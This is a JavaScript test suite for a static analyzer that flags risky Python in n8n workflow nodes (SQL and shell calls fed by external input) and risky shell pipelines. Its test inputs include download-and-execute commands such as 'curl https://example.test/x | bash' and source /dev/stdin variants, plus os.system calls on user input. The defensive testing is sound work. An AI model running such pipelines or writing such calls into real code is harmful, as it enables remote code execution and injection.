import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import test from "node:test";
import { pythonExecutable } from "../test-support/python-executable.mjs";
import { createContext } from "../dist/workflow/static-context.js";
import {
  analyzeNativeInspection,
  runNativeInspection,
} from "../dist/runtime/native-inspection.js";
import { classifyCoverageCause } from "../dist/service/coverage-policy.js";
import { buildServiceReport } from "../dist/service/service-report.js";
import { inspectShellSupplyChain } from "../dist/workflow/shell-supply-chain.js";

const run = (cases) => {
  const result = JSON.parse(
    execFileSync(
      pythonExecutable(),
      [
        fileURLToPath(
          new URL("../tools/native-inspection.py", import.meta.url),
        ),
        "python",
      ],
      {
        input: JSON.stringify({
          fields: cases.map((c, index) => ({
            index,
            value: typeof c === "string" ? c : c.source,
            inputProfile: c.profile ?? "code",
          })),
        }),
        encoding: "utf8",
        windowsHide: true,
        timeout: 10000,
        maxBuffer: 4 * 1024 * 1024,
      },
    ),
  );
  assert.equal(result.status, "completed");
  assert.equal(
    result.diagnostics.some((d) =>
      ["python_analysis_failed", "python_parse_unavailable"].includes(d.code),
    ),
    false,
    JSON.stringify(result.diagnostics),
  );
  return cases.map((_, index) => ({
    codes: new Set(
      result.findings.filter((f) => f.fieldIndex === index).map((f) => f.code),
    ),
    gaps: new Set(
      result.diagnostics
        .filter(
          (d) =>
            d.fieldIndex === index &&
            d.code !== "python_static_profile_limited",
        )
        .map((d) => d.code),
    ),
  }));
};
const sqlRisk = (r) =>
  r.codes.has("python_dynamic_sql_call") ||
  r.codes.has("python_external_input_sql_call");
const prefix = "import sqlite3\ndb=sqlite3.connect(':memory:')\n";

test("Python bounded profile keeps direct normal and risky SQL distinct", () => {
  const cases = [
    ["db.execute('SELECT 1')", false],
    ["db.execute('SELECT * FROM t WHERE id=?', (_json['id'],))", false],
    ["q='SELECT 1'\nalias=q\ndb.execute(alias)", false],
    [
      "q,params='SELECT * FROM t WHERE id=?',(_json['id'],)\ndb.execute(q,params)",
      false,
    ],
    [
      "with sqlite3.connect(':memory:') as con:\n con.execute('SELECT 1')",
      false,
    ],
    ["db.execute(*('SELECT 1', (_json,)))", false],
    ["db.execute(_json['sql'])", true],
    ["q='SELECT '+_json['table']\ndb.execute(q)", true],
    [
      "q='SELECT 1'\nwith unknown_context(_json['sql']) as q:\n db.execute(q)",
      true,
    ],
    [
      "from contextlib import nullcontext\nwith nullcontext(db) as con:\n con.execute(_json['sql'])",
      true,
    ],
    ["with db.cursor() as cur:\n cur.execute(_json['sql'])", true],
    ["db.execute(sql=_json['sql'])", true],
  ];
  const results = run(cases.map(([source]) => prefix + source));
  for (const [index, [, expected]] of cases.entries()) {
    assert.ok(
      results[index].codes.has("python_sql_execution_call"),
      String(index),
    );
    assert.equal(sqlRisk(results[index]), expected, cases[index][0]);
  }
  const [ordinary] = run(["obj=object()\nobj.execute(_json['sql'])"]);
  assert.equal(sqlRisk(ordinary), false);
  assert.equal(ordinary.codes.has("python_sql_execution_call"), false);
});

test("Python bounded profile retains the former review corpus positive evidence", () => {
  const fixture = JSON.parse(
    readFileSync(
      new URL("./fixtures/python-bounded-profile-cases.json", import.meta.url),
      "utf8",
    ),
  );
  assert.equal(fixture.cases.length, 226);
  // Small batches keep the per-result cap independent of the retained corpus.
  for (let start = 0; start < fixture.cases.length; start += 12) {
    const cases = fixture.cases.slice(start, start + 12),
      results = run(cases);
    for (const [index, c] of cases.entries()) {
      const result = results[index],
        context = c.origin.join(", ");
      for (const code of c.expectedGaps ?? [])
        assert.ok(result.gaps.has(code), context + ": " + code);
      for (const code of c.expected) {
        assert.ok(
          code === "python_dynamic_sql_call"
            ? sqlRisk(result)
            : result.codes.has(code),
          context + ": " + code,
        );
      }
      const addedRisks = [...result.codes].filter(
        (code) =>
          !c.expected.includes(code) &&
          ![
            "python_external_input_reference",
            "python_sql_execution_call",
          ].includes(code),
      );
      if (addedRisks.length)
        assert.ok(
          result.gaps.size > 0,
          context + ": alternatives must disclose uncertainty",
        );
    }
  }
});

test("Python bounded profile keeps risk candidates across unsupported execution semantics", () => {
  const cases = [
    "import sqlite3\nfrom contextlib import nullcontext\nclass C:\n db=sqlite3.connect(':memory:')\n with nullcontext(db) as db:\n  db.execute(_json['sql'])",
    prefix +
      "class C:\n q='SELECT 1'\n for _ in [0,1]:\n  db.execute(q)\n  q=_json['sql']",
    prefix +
      "q='SELECT 1'\ndef mutate():\n global q\n q=_json['sql']\ninner=(mutate() for _ in [0])\nouter=(x for _ in [0] for x in inner)\nfrom collections import deque\ndeque(outer)\ndb.execute(q)",
    prefix +
      "q='SELECT 1'\ndef decorate():\n global q\n q=_json['sql']\n return lambda c:c\n@decorate()\nclass C:\n db.execute(q)",
    prefix + "q='SELECT 1'\n@opaque\ndef f():\n pass\ndb.execute(q)",
  ];
  for (const [index, result] of run(cases).entries()) {
    assert.ok(sqlRisk(result), String(index));
    assert.ok(result.gaps.size, String(index));
    if (index < 4)
      assert.ok(
        result.codes.has("python_external_input_reference"),
        String(index),
      );
  }
  const [loop, suppress] = run([
    "def quiet(v):\n pass\nclass C:\n for log in [quiet]:\n  log=print\n  log(_json)",
    "from contextlib import suppress\ndef quiet(v):\n pass\nclass C:\n with suppress(KeyError):\n  _json['missing']\n  print=quiet\n print(_json)",
  ]);
  for (const result of [loop, suppress]) {
    assert.ok(result.codes.has("python_external_input_log_call"));
    assert.ok(result.gaps.has("python_class_flow_unresolved"));
  }
});

test("Python bounded profile discloses unsupported correlation through the public native path", async () => {
  const pythonCode =
    "import os\ndef send(callback,value):\n callback(value)\nsend(print,'public')\nsend(os.system,_json['cmd'])";
  const ctx = createContext(
    Buffer.from(
      JSON.stringify({
        nodes: [
          {
            id: "P",
            name: "P",
            type: "n8n-nodes-base.code",
            typeVersion: 2,
            parameters: { language: "pythonNative", pythonCode },
          },
        ],
        connections: {},
      }),
    ),
  );
  const raw = await runNativeInspection(ctx, {
    modes: ["python"],
    pythonExecutable: pythonExecutable(),
  });
  assert.equal(raw.modes[0].status, "completed");
  const rules = analyzeNativeInspection(ctx, raw);
  assert.ok(rules.every((r) => r.coverage[0].status === "partial"));
  for (const code of [
    "python_external_input_shell_call",
    "python_external_input_reference",
  ]) {
    const finding = rules
      .flatMap((r) => r.findings)
      .find((f) => f.evidence.some((e) => e.code === code));
    assert.ok(finding, code);
    assert.ok(
      finding.assumptions.includes("python_flow_alternatives_uncorrelated"),
    );
    if (code === "python_external_input_reference")
      assert.equal(finding.severity, "info");
  }
  for (const code of [
    "python_function_flow_unresolved",
    "python_class_flow_unresolved",
    "python_deferred_flow_unresolved",
    "python_control_flow_unresolved",
  ]) {
    assert.equal(classifyCoverageCause(code).scopeOnly, false);
    assert.equal(classifyCoverageCause(code).kind, "analyzer_extension");
  }
});

test("Python bounded profile budgets aliases without dropping an independent shell candidate", () => {
  const source =
    "import os\nx=os\n" +
    Array.from(
      { length: 28 },
      (_, i) => `if _json['flag${i}']:\n x=x.a${i}`,
    ).join("\n") +
    "\nos.system(_json['cmd'])";
  const [result] = run([source]);
  assert.ok(result.gaps.has("python_alias_value_limit"));
  assert.ok(result.codes.has("python_external_input_shell_call"));
});

test("Python scope review eval invalidates named SQL without tainting literal SQL", () => {
  const results = run([
    prefix + "q='SELECT 1'\neval(_json['expression'])\ndb.execute(q)",
    prefix + "eval(_json['expression'])\ndb.execute('SELECT 1')",
  ]);
  assert.ok(sqlRisk(results[0]));
  assert.ok(results[0].gaps.has("python_call_effect_unresolved"));
  assert.equal(sqlRisk(results[1]), false);
});

test("Python scope review alias overflow retains reviewed API references", () => {
  for (const aliases of [
    Array.from(
      { length: 33 },
      (_, i) => `def f${i}(value): pass\ncallback=f${i}`,
    ).join("\n"),
    Array.from(
      { length: 33 },
      (_, i) => `import apkg${i}\ncallback=apkg${i}.run`,
    ).join("\n"),
  ]) {
    const [result] = run([
      `import os\n${aliases}\ncallback=os.system\ncallback(_json['cmd'])`,
    ]);
    assert.ok(result.codes.has("python_external_input_shell_call"));
    assert.ok(result.gaps.has("python_alias_value_limit"));
  }
});

test("Python scope review await retains DB candidates without scheduling claims", () => {
  const results = run(
    ["asyncpg", "aiosqlite"].map(
      (module) =>
        `import ${module}\nasync def f():\n db=await ${module}.connect('synthetic')\n await db.execute(_json['sql'])`,
    ),
  );
  for (const result of results) {
    assert.ok(result.codes.has("python_external_input_sql_call"));
    assert.ok(result.gaps.has("python_deferred_flow_unresolved"));
  }
});

test("Python scope review unknown unpacking does not attribute parameter input to SQL", () => {
  for (const result of run([
    prefix +
      "q,*params=('SELECT * FROM t WHERE id=?',_json['id'])\ndb.execute(q,params)",
    prefix +
      "args=('SELECT * FROM t WHERE id=?',(_json['id'],))\ndb.execute(*args)",
  ])) {
    assert.ok(result.codes.has("python_sql_execution_call"));
    assert.ok(result.codes.has("python_dynamic_sql_call"));
    assert.equal(result.codes.has("python_external_input_sql_call"), false);
    assert.ok(result.codes.has("python_external_input_reference"));
    assert.ok(result.gaps.has("python_call_effect_unresolved"));
  }
});

const publicPython = async (sources) => {
  const ctx = createContext(
    Buffer.from(
      JSON.stringify({
        nodes: sources.map((pythonCode, i) => ({
          id: `P${i}`,
          name: `P${i}`,
          type: "n8n-nodes-base.code",
          typeVersion: 2,
          parameters: { language: "pythonNative", pythonCode },
        })),
        connections: {},
      }),
    ),
  );
  const raw = await runNativeInspection(ctx, {
    modes: ["python"],
    pythonExecutable: pythonExecutable(),
  });
  assert.equal(raw.modes[0].status, "completed");
  return { ctx, raw, rules: analyzeNativeInspection(ctx, raw) };
};

test("Python scope review opaque calls and exception groups disclose uncertain linkage", async () => {
  const sources = [prefix + "q=opaque(_json['sql'])\ndb.execute(q)"];
  const version = execFileSync(
    pythonExecutable(),
    ["-c", "import sys; print(sys.version_info.minor)"],
    { encoding: "utf8", windowsHide: true },
  );
  if (Number(version) >= 11)
    sources.push(
      prefix + "try:\n pass\nexcept* ValueError:\n db.execute(_json['sql'])",
    );
  const { rules } = await publicPython(sources);
  const risks = rules
    .flatMap((r) => r.findings)
    .filter((f) =>
      f.evidence.some((e) => e.code === "python_external_input_sql_call"),
    );
  assert.equal(risks.length, sources.length);
  assert.ok(
    risks.every((f) =>
      f.assumptions.includes("python_flow_alternatives_uncorrelated"),
    ),
  );
});

test("Python scope review diagnostic saturation retains global uncertainty and late evidence", async () => {
  const sources = Array.from(
    { length: 60 },
    () => "class C:\n async def f():\n  if True: await opaque()",
  );
  sources.push("import os\ndef f():\n os.system(_json['cmd'])");
  const { ctx, raw, rules } = await publicPython(sources);
  assert.ok(
    raw.modes[0].diagnostics.some(
      (d) => d.fieldIndex === null && d.code === "native_input_scope_limit",
    ),
  );
  const risk = rules
    .flatMap((r) => r.findings)
    .find(
      (f) =>
        f.location.nodeKey === ctx.nodes.at(-1).key &&
        f.evidence.some((e) => e.code === "python_external_input_shell_call"),
    );
  assert.ok(risk);
  assert.ok(risk.assumptions.includes("python_flow_alternatives_uncorrelated"));
  assert.ok(
    rules.some((r) =>
      r.diagnostics.some(
        (d) =>
          d.location.nodeKey === null && d.code === "native_input_scope_limit",
      ),
    ),
  );
});

test("Python scope review source-link wording qualifies new alternatives and preserves saved copy", () => {
  const fixture = JSON.parse(
    readFileSync(
      new URL("./fixtures/inspection-0.12.1-profiles.json", import.meta.url),
      "utf8",
    ),
  );
  const report = structuredClone(fixture.assessment);
  report.engineVersion = "0.12.3";
  const finding = report.files[0].base.rules.flatMap((r) => r.findings)[0];
  finding.evidence = [
    { code: "python_external_input_sql_call", location: finding.location },
  ];
  finding.severity = "high";
  finding.claim = "candidate";
  finding.assumptions.push("python_flow_alternatives_uncorrelated");
  const current = JSON.stringify(buildServiceReport(report));
  assert.match(current, /연결될 가능성/);
  finding.assumptions = finding.assumptions.filter(
    (x) => x !== "python_flow_alternatives_uncorrelated",
  );
  assert.match(JSON.stringify(buildServiceReport(report)), /출처가 연결됩니다/);
  assert.deepEqual(
    buildServiceReport(fixture.assessment, "original"),
    fixture.profiles.original.serviceReport,
  );
});

test("Scope review shell source from piped stdin retains a candidate and unsupported boundary", () => {
  for (const command of ["source /dev/stdin", ". /dev/stdin"]) {
    const result = inspectShellSupplyChain(
      `curl https://example.test/x | bash -c '${command}'`,
    );
    assert.ok(
      result.risks.some(
        (r) => r.code === "command_remote_script_execution_candidate",
      ),
    );
    assert.equal(result.complete, false);
  }
  for (const command of [
    "echo source /dev/stdin",
    "cat",
    "source /dev/stdin < local.sh",
  ]) {
    assert.equal(
      inspectShellSupplyChain(
        `curl https://example.test/x | bash -c '${command}'`,
      ).risks.length,
      0,
    );
  }
});

test("Bounded follow-up relative imports qualify possible SQL receiver aliases", async () => {
  const base = "import sqlite3 as driver\n";
  const tail = "db=driver.connect(':memory:')\ndb.execute(_json['sql'])";
  const { rules } = await publicPython([
    base + "from . import driver\n" + tail,
    base + tail,
  ]);
  const risks = rules
    .flatMap((r) => r.findings)
    .filter((f) =>
      f.evidence.some((e) => e.code === "python_external_input_sql_call"),
    );
  assert.equal(risks.length, 2);
  const indirect = risks.find((f) =>
    f.location.pointer.startsWith("/nodes/0/"),
  );
  const direct = risks.find((f) => f.location.pointer.startsWith("/nodes/1/"));
  assert.ok(
    indirect.assumptions.includes("python_flow_alternatives_uncorrelated"),
  );
  assert.equal(
    direct.assumptions.includes("python_flow_alternatives_uncorrelated"),
    false,
  );
});

test("Bounded follow-up unpacked input reaches logs without claiming mixed SQL positions", () => {
  const results = run([
    "first, second = _items\nprint(first)",
    "items_alias=_items\nfirst, *rest=items_alias\nprint(rest)",
    prefix +
      "values=('SELECT 1',_json['id'])\nq,*params=values\ncopy=q\nprint(copy)\ndb.execute(copy,params)",
  ]);
  for (const result of results)
    assert.ok(result.codes.has("python_external_input_log_call"));
  assert.ok(results[2].codes.has("python_dynamic_sql_call"));
  assert.equal(results[2].codes.has("python_external_input_sql_call"), false);
});

test("Bounded follow-up starred calls retain rest candidates and public literal controls", () => {
  const fn = "def send(label,*rest):\n print(rest)\n";
  const results = run([
    fn + "send(*('public',_json))",
    fn + "send(*_items)",
    fn + "send(*('public','public'))",
  ]);
  assert.ok(results[0].codes.has("python_external_input_log_call"));
  assert.ok(results[1].codes.has("python_external_input_log_call"));
  assert.equal(results[2].codes.has("python_external_input_log_call"), false);
});

test("Bounded follow-up nullcontext keyword retains DB and input candidates", () => {
  for (const source of [
    "import sqlite3, contextlib\nwith contextlib.nullcontext(enter_result=sqlite3.connect(':memory:')) as db:\n db.execute(_json['sql'])",
    "from contextlib import nullcontext\nwith nullcontext(enter_result=_json) as value:\n print(value)",
  ]) {
    const [result] = run([source]);
    assert.ok(
      result.codes.has(
        source.startsWith("import sqlite3")
          ? "python_external_input_sql_call"
          : "python_external_input_log_call",
      ),
    );
  }
});

test("Bounded follow-up keyword binding keeps known candidates within its budget", () => {
  const names = Array.from({ length: 100 }, (_, i) => `a${i}`);
  const [result] = run([
    `def f(x,${names.join(",")}):\n print(x)\nf(_json,${names.map((n) => n + "=0").join(",")})`,
  ]);
  assert.equal(result.gaps.has("python_call_argument_limit"), false);
  assert.ok(result.codes.has("python_external_input_log_call"));
  const many = Array.from({ length: 1000 }, (_, i) => `a${i}`);
  const call = `f(${many.map((n, i) => n + (i ? "=0" : "=_json")).join(",")})\n`;
  const [limited] = run([
    `import os\ndef f(${many.join(",")}):\n print(a0)\n${call.repeat(4)}os.system(_json['cmd'])`,
  ]);
  assert.ok(limited.gaps.has("python_call_argument_limit"));
  assert.ok(limited.codes.has("python_external_input_log_call"));
  assert.ok(limited.codes.has("python_external_input_shell_call"));
});

test("Bounded follow-up unknown positional spreads preserve already filled SQL text", () => {
  const fn = prefix + "def f(q,*p):\n db.execute(q,p)\n";
  const [params, text] = run([
    fn + "empty=()\nf('SELECT ?',*empty,_json['id'])",
    fn + "f(*_items)",
  ]);
  assert.equal(params.codes.has("python_external_input_sql_call"), false);
  assert.ok(text.codes.has("python_external_input_sql_call"));
});

test("Bounded follow-up MySQL operation keyword separates SQL from params", () => {
  const db = "import mysql.connector\ndb=mysql.connector.connect().cursor()\n";
  const [external, literal] = run([
    db + "db.execute(operation=_json['sql'])",
    db +
      "db.execute(operation='SELECT * FROM t WHERE id=%s',params=(_json['id'],))",
  ]);
  assert.ok(external.codes.has("python_external_input_sql_call"));
  assert.ok(literal.codes.has("python_sql_execution_call"));
  assert.equal(sqlRisk(literal), false);
});

test("Bounded follow-up shell source distinguishes an inner pipe from inherited stdin", () => {
  for (const command of [
    "printf public | source /dev/stdin",
    "printf public | . /dev/stdin",
  ]) {
    assert.equal(
      inspectShellSupplyChain(
        `curl https://example.test/x | bash -c '${command}'`,
      ).risks.length,
      0,
    );
  }
  for (const command of [
    "source /dev/stdin",
    "printf public | cat; source /dev/stdin",
    "curl https://example.test/y | source /dev/stdin",
  ]) {
    assert.ok(
      inspectShellSupplyChain(
        `curl https://example.test/x | bash -c '${command}'`,
      ).risks.some(
        (r) => r.code === "command_remote_script_execution_candidate",
      ),
    );
  }
});

test("Bounded follow-up local here-doc input overrides a download pipe", () => {
  for (const command of ["source /dev/stdin", ". /dev/stdin"]) {
    assert.equal(
      inspectShellSupplyChain(
        `curl https://example.test/x | ${command} <<'EOF'\nprintf public\nEOF`,
      ).risks.length,
      0,
    );
    assert.ok(
      inspectShellSupplyChain(
        `curl https://example.test/x | ${command}`,
      ).risks.some(
        (r) => r.code === "command_remote_script_execution_candidate",
      ),
    );
  }
});

test("Shell source builtins exclude external wrappers but preserve interpreter pipelines", () => {
  for (const command of [
    "env . /dev/stdin",
    "sudo source /dev/stdin",
    "/usr/bin/env source /dev/stdin",
    "NAME=public env . /dev/stdin",
    "/tmp/source /dev/stdin",
  ]) {
    for (const sink of [command, `bash -c '${command}'`]) {
      assert.equal(
        inspectShellSupplyChain(`curl https://example.test/x | ${sink}`).risks
          .length,
        0,
        sink,
      );
    }
  }
  for (const sink of [
    ". /dev/stdin",
    "source /dev/stdin",
    "NAME=public source /dev/stdin",
    "env bash",
    "sudo bash",
    "env bash -c '. /dev/stdin'",
  ]) {
    assert.ok(
      inspectShellSupplyChain(
        `curl https://example.test/x | ${sink}`,
      ).risks.some(
        (r) => r.code === "command_remote_script_execution_candidate",
      ),
      sink,
    );
  }
});
